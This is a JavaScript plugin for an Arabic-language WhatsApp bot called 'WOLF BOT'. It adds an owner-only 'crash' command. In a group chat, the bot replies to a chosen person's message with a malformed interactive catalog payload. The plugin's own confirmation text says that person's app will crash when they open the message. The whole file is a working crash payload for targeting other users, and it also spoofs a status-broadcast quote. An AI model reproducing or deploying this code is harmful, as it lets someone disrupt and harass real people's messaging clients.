// plugins/كراش.js
// ⤹ ℝ𝔼ℕℤ𝕆 𝔸𝕃𝔼𝕏 𝔻𝕀𝕍 ⤾

let fuckRepley = {
  key: {
    remoteJid: 'status@broadcast',
    participant: '0@s.whatsapp.net'
  },
  message: {
    documentMessage: {
      title: '𝑾𝑶𝑳𝑭 𝑩𝑶𝑻'
    }
  }
}

let handler = async (m, { conn }) => {
  if (!m.quoted) {
    return conn.sendMessage(m.chat, {
      text: `╮───━ 〘 طـريـقـة الاسـتـخـدام 〙 ━──►
*┃╻💡╹↵ قم بالرد على رسالة الشخص في المجموعة*
*┃╻📝╹↵ مثال:* رد على رسالته واكتب .كراش
╰─────━─━───━───►
> 𝑾𝑶𝑳𝑭 𝑩𝑶𝑻`
    }, { quoted: fuckRepley });
  }

  // ✅ التأكد من أن الأمر في مجموعة
  if (!m.isGroup) {
    return conn.sendMessage(m.chat, {
      text: `╮───━ 〘 خـطـأ 〙 ━──►
*┃╻❌╹↵ هذا الأمر يعمل في المجموعات فقط*
╰─────━─━───━───►
> 𝑾𝑶𝑳𝑭 𝑩𝑶𝑻`
    }, { quoted: fuckRepley });
  }

  await conn.sendMessage(m.chat, { react: { text: '⏳', key: m.key } });

  try {
    // ✅ نفس الطريقة بالظبط
    await conn.relayMessage(m.chat, {
      interactiveMessage: {
        nativeFlowMessage: {
          buttons: [{ name: 'catalog_message', buttonParamsJson: '{}' }]
        }
      }
    }, {
      additionalNodes: [{ tag: 'biz', attrs: { native_flow_name: 'catalog_message' } }],
      messageId: m.quoted.id
    });

    await conn.sendMessage(m.chat, { 
      text: `╮───━ 〘 تـم الـتـنـفـيـذ 〙 ━──►
*┃╻✅╹↵ تم إرسال الكراش للشخص المستهدف*
*┃╻💡╹↵ لو فتح الرسالة هتكراش معاه*
╰─────━─━───━───►
> 𝑾𝑶𝑳𝑭 𝑩𝑶𝑻`
    }, { quoted: fuckRepley });

    await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

  } catch (error) {
    console.error('Crash Error:', error);
    await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
    await conn.sendMessage(m.chat, {
      text: `╮───━ 〘 خـطـأ 〙 ━──►
*┃╻❌╹↵ ${error.message || 'حدث خطأ أثناء التنفيذ'}*
*┃╻💡╹↵ تأكد من أن البوت مشرف في المجموعة*
╰─────━─━───━───►
> 𝑾𝑶𝑳𝑭 𝑩𝑶𝑻`
    }, { quoted: fuckRepley });
  }
}

handler.help = ['كراش'];
handler.tags = ['owner'];
handler.command = ['كراش', 'crash'];
handler.owner = true;
handler.group = true;

export default handler;